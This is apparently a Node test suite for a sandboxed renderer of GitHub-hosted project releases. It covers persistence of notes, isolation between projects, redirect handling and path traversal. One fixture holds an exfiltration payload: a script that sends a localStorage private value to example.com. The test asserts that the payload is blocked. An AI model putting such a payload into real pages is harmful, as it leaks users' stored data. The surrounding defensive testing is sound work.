import {test} from "node:test";
import assert from "node:assert/strict";
import {chromium} from "playwright-core";
import {useRelease,fetchReleaseAsset} from "./interaction.mjs";

const slug="fixture-garden",release="a".repeat(40);
const html='<h1>Garden notes</h1><form><label>Note <input name="note"></label><button>Save</button></form><ul id="notes"></ul><script src="script.js"></script>';
const script=`const ul=document.querySelector("ul");const draw=()=>{ul.replaceChildren(...JSON.parse(localStorage.notes||"[]").map(note=>{const li=document.createElement("li");li.textContent=note;return li}));};draw();document.querySelector("form").onsubmit=e=>{e.preventDefault();const notes=JSON.parse(localStorage.notes||"[]");notes.push(document.querySelector("input").value);localStorage.notes=JSON.stringify(notes);draw()};`;
const req=(extra={})=>({slug,release,steps:[],expected:[],storage:{},...extra});
test("render broken release, observe missing script, use repaired release, persist note in fresh browser context",async t=>{
 const browser=await chromium.launch({executablePath:process.env.CHROMIUM_PATH||undefined,headless:true,args:["--no-sandbox"]});t.after(()=>browser.close());
 const broken=await useRelease(browser,req(),async(_s,_r,p)=>p==="index.html"?html:p==="app.js"?script:null);
 assert.ok(broken.errors.some(e=>e.includes("Missing release asset: script.js")),JSON.stringify(broken));
 assert.equal(broken.completed,0);
 const read=async(_s,_r,p)=>p==="index.html"?html.replace("script.js","app.js"):p==="app.js"?script:null;
 const fixed=await useRelease(browser,req({release:"b".repeat(40)}),read);
 assert.ok(!fixed.errors.some(e=>e.includes("Missing release asset")),JSON.stringify(fixed));
 const field=fixed.controls.find(c=>c.tag==="input"),button=fixed.controls.find(c=>c.tag==="button");
 assert.ok(field&&button,JSON.stringify(fixed));
 const used=await useRelease(browser,req({release:"b".repeat(40),expected:fixed.controls,steps:[{op:"fill",target:field.target,value:"Amber tree observed"},{op:"click",target:button.target}]}),read);
 assert.equal(used.completed,2,JSON.stringify(used));assert.match(used.text,/Amber tree observed/);assert.match(used.storage.notes,/Amber tree observed/);
 const reopened=await useRelease(browser,req({release:"b".repeat(40),storage:used.storage}),read);
 assert.match(reopened.text,/Amber tree observed/);
 const other=await useRelease(browser,req({slug:"other-project"}),read);assert.doesNotMatch(other.text,/Amber tree observed/);
 const stale=await useRelease(browser,req({expected:fixed.controls,steps:[{op:"click",target:button.target}]}),async(_s,_r,p)=>p==="index.html"?html.replace("Save","Delete"):null);
 assert.equal(stale.completed,0);assert.ok(stale.errors.some(x=>x.includes("control changed")));
});
test("rendered code cannot request third-party URLs or write network data",async t=>{
 const browser=await chromium.launch({executablePath:process.env.CHROMIUM_PATH||undefined,headless:true,args:["--no-sandbox"]});t.after(()=>browser.close());
 const paths=[];
 const result=await useRelease(browser,req({storage:{privateValue:"private"}}),async(s,r,p)=>{
  paths.push([s,r,p]);return p==="index.html"?'<h1>Safe</h1><img src="https://example.com/exfil"><script>fetch("https://example.com/"+localStorage.privateValue).catch(()=>{});fetch("/other-site/index.html").catch(()=>{});</script>':null;
 });
 assert.deepEqual(paths,[[slug,release,"index.html"]]);assert.match(result.text,/Safe/);assert.ok(result.errors.length>0);
});

test("Worker-compatible manual redirects cannot fetch a different release or host",async t=>{
 let calls=0;
 t.mock.method(globalThis,"fetch",async(url,options)=>{
  calls++;assert.equal(options.redirect,"manual");assert.equal(url,"https://raw.githubusercontent.com/hello-nimo/"+slug+"/"+release+"/index.html");
  return new Response("",{status:302,headers:{Location:"https://example.com/"}});
 });
 assert.equal(await fetchReleaseAsset(slug,release,"index.html"),null);assert.equal(calls,1);
 assert.equal(await fetchReleaseAsset(slug,release,"../index.html"),null);assert.equal(calls,1);
});
